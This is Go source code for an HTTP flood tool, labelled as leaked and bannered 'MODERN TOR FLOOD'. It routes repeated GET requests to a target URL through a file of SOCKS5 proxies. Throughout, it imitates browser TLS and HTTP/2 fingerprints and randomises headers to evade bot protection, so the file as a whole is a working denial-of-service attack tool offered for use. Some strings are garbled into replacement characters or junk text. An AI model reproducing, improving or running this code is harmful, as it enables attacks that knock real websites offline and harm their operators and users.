// DECOMPILED AND LEAKED BY @m85xploitGOD/@goflooder/@m85301

package main

import (
        "bufio"
        "context"
        "flag"
        "fmt"
        "math/rand"
        "net/url"
        "os"
        "strings"
        "time"

        ants "github.com/panjf2000/ants"

        fhttp "github.com/bogdanfinn/fhttp"
        "github.com/bogdanfinn/fhttp/http2"
        utls "github.com/bogdanfinn/utls"
        "h12.io/socks"
)

type Config struct {
        Verbose   bool
        ProxyFile string
        Target    string
        R         int 
        N         int 
        Duration  int 
}

type TransportSettings struct {
        SupportedVersions  []uint16
        CipherSuites       []uint16
        SupportedGroups    []utls.CurveID
        SettingsFrame      map[http2.SettingID]uint32
        SettingsFrameOrder []http2.SettingID
        PseudoHeaderOrder  []string
        ConnectionFlow     uint32
        Proxies            []string
        CurrentIndex       int
}

type ProxyManager struct {
        Config            *Config
        TransportSettings *TransportSettings
}

type RequestManager struct {
        Config            *Config
        TransportSettings *TransportSettings
}

func NewConfig() *Config {
        return &Config{
                R:        10,
                N:        1,
                Duration: 5,
        }
}

func NewTransportSettings() *TransportSettings {
        return &TransportSettings{
                
                SupportedVersions: []uint16{0xfafa, 0x0304, 0x0303},
                CipherSuites: []uint16{
                        0x1301, 0x1302, 0x1303,         
                        0xc02b, 0xc02f,                 
                        0xcca9, 0xcca8,                 
                        0xc02c, 0xc030,                 
                        0x009c, 0x009d,                 
                },
                SupportedGroups: []utls.CurveID{
                        0x001d, 
                        0x0017, 
                        0x0018, 
                        0x0019, 
                        0x0100, 
                        0x0101,
                },
                SettingsFrame: map[http2.SettingID]uint32{
                        http2.SettingHeaderTableSize:   0x10000,
                        http2.SettingInitialWindowSize: 0x20000,
                        http2.SettingMaxFrameSize:      0x4000,
                },
                SettingsFrameOrder: []http2.SettingID{
                        http2.SettingHeaderTableSize,
                        http2.SettingInitialWindowSize,
                        http2.SettingMaxFrameSize,
                },
                PseudoHeaderOrder: []string{":method", ":path", ":authority", ":scheme"},
                ConnectionFlow:    0xbf0001,
                CurrentIndex:      -1,
        }
}

func (pm *ProxyManager) ReadProxies() {
        file, err := os.Open(pm.Config.ProxyFile)
        if err != nil {
                return
        }
        defer file.Close()

        scanner := bufio.NewScanner(file)
        for scanner.Scan() {
                line := strings.TrimSpace(scanner.Text())
                pm.TransportSettings.Proxies = append(pm.TransportSettings.Proxies, line)
        }
}

func (rm *RequestManager) RandomHeader() fhttp.Header {
        rand.Seed(time.Now().UnixNano())

        
        osVersion := rand.Intn(15) + 100
        userAgent := fmt.Sprintf("Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/%d.0", osVersion)

        header := make(fhttp.Header, 11)
        header["user-agent"] = []string{userAgent}
        header["accept"] = []string{"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"}
        header["accept-language"] = []string{"ru-RU,ru;q=0.8,en-US;q=0.5,en;q=0.3"}
        header["accept-encoding"] = []string{"gzip, deflate, br"}
        header["upgrade-insecure-requests"] = []string{"1"}
        header["sec-fetch-dest"] = []string{"document"}
        header["sec-fetch-mode"] = []string{"navigate"}
        header["sec-fetch-site"] = []string{"none"}
        header["sec-fetch-user"] = []string{"?1"}
        header["te"] = []string{"trailers"}
        header["Header-Order:"] = []string{
                "user-agent",
                "accept",
                "accept-language",
                "accept-encoding",
                "upgrade-insecure-requests",
                "sec-fetch-dest",
                "sec-fetch-mode",
                "sec-fetch-site",
                "sec-fetch-user",
                "te",
        }
        return header
}

func (rm *RequestManager) Start(proxy string) {
        ts := rm.TransportSettings

        dialSocksProxy := socks.Dial(fmt.Sprintf("%s://%s", "socks5", proxy))

        parsedURL, err := url.Parse(rm.Config.Target)
        if err != nil {
                fmt.Fprintln(os.Stdout, "203125Accept-LanguageX-Fo", err) 
                os.Exit(1)
        }

        tlsConfig := &utls.Config{
                ServerName:         parsedURL.Host,
                NextProtos:         []string{"h2", "http/1.1"},
                MinVersion:         ts.SupportedVersions[len(ts.SupportedVersions)-1], 
                MaxVersion:         ts.SupportedVersions[0],                           
                CipherSuites:       ts.CipherSuites,
                CurvePreferences:   ts.SupportedGroups,
                ClientSessionCache: utls.NewLRUClientSessionCache(64),
                OmitEmptyPsk:       true, 
                InsecureSkipVerify: true,
        }

        transport := &fhttp.Transport{
                Dial: dialSocksProxy, 
        }
        transport.TLSClientConfig = tlsConfig
        transport.ForceAttemptHTTP2 = true

        
        
        t2, _ := http2.ConfigureTransports(transport)
        t2.Settings = ts.SettingsFrame
        t2.SettingsOrder = ts.SettingsFrameOrder
        t2.PseudoHeaderOrder = ts.PseudoHeaderOrder
        t2.ConnectionFlow = ts.ConnectionFlow

        client := &fhttp.Client{Transport: transport}

        req, err := fhttp.NewRequestWithContext(context.Background(), "GET", rm.Config.Target, nil)
        if err != nil {
                os.Exit(1)
        }
        req.Header = rm.RandomHeader()

        resp, err := client.Do(req)
        if err != nil {
                return
        }
        defer resp.Body.Close()

        pool, _ := ants.NewPool(rm.Config.R)
        defer pool.Release()

        for i := 0; i < rm.Config.R; i++ {
                go func() {
                        ticker := time.NewTicker(time.Second / time.Duration(rm.Config.R))
                        defer ticker.Stop()
                        for range ticker.C {
                                resp, err := client.Do(req)
                                if err != nil {
                                        return
                                }
                                resp.Body.Close()
                        }
                }()
        }
}

func main() {
        rand.Seed(time.Now().UnixNano())

        config := NewConfig()
        ts := NewTransportSettings()

        
        
        flag.IntVar(&config.R, "r", 10, "\uFFFD\uFFFD\uFFFD\uFFFD")
        flag.IntVar(&config.N, "t", 1, "\uFFFD\uFFFD\uFFFD\uFFFD\uFFFD \uFFFD\uFFFD\uFFFD\uFFFD\uFFFD")
        flag.IntVar(&config.Duration, "s", 5, "\uFFFD\uFFFD\uFFFD\uFFFD\uFFFD \uFFFD\uFFFD\uFFFD\uFFFD\uFFFD")
        flag.StringVar(&config.Target, "u", "", "<3")
        flag.StringVar(&config.ProxyFile, "p", "", "<3")
        flag.Parse()

        if config.Target == "" || config.ProxyFile == "" {
                
                banner := "META " + "\x1b[31m" + "|" + "\x1b[0m" +
                        " MODERN TOR FLOOD " + "\x1b[31m" + "|" + "\x1b[0m" + " Ceramic."
                fmt.Fprintln(os.Stdout, banner)
                
                
                banner2 := banner + strings.Repeat("\x1b[31m\x1b[0m", 12)
                fmt.Fprintln(os.Stdout, banner2)
                os.Exit(1)
        }

        proxyManager := &ProxyManager{Config: config, TransportSettings: ts}
        requestManager := &RequestManager{Config: config, TransportSettings: ts}
        proxyManager.ReadProxies()

        pool, _ := ants.NewPool(config.N)

        
        
        for i := 0; i < config.R; i++ {
                pm, rm := proxyManager, requestManager
                pool.Submit(func() {
                        for _, proxy := range pm.TransportSettings.Proxies {
                                p := proxy
                                go rm.Start(p)
                        }
                })
        }

        time.Sleep(time.Duration(config.Duration) * time.Second)
        pool.Release()
        os.Exit(1)
}
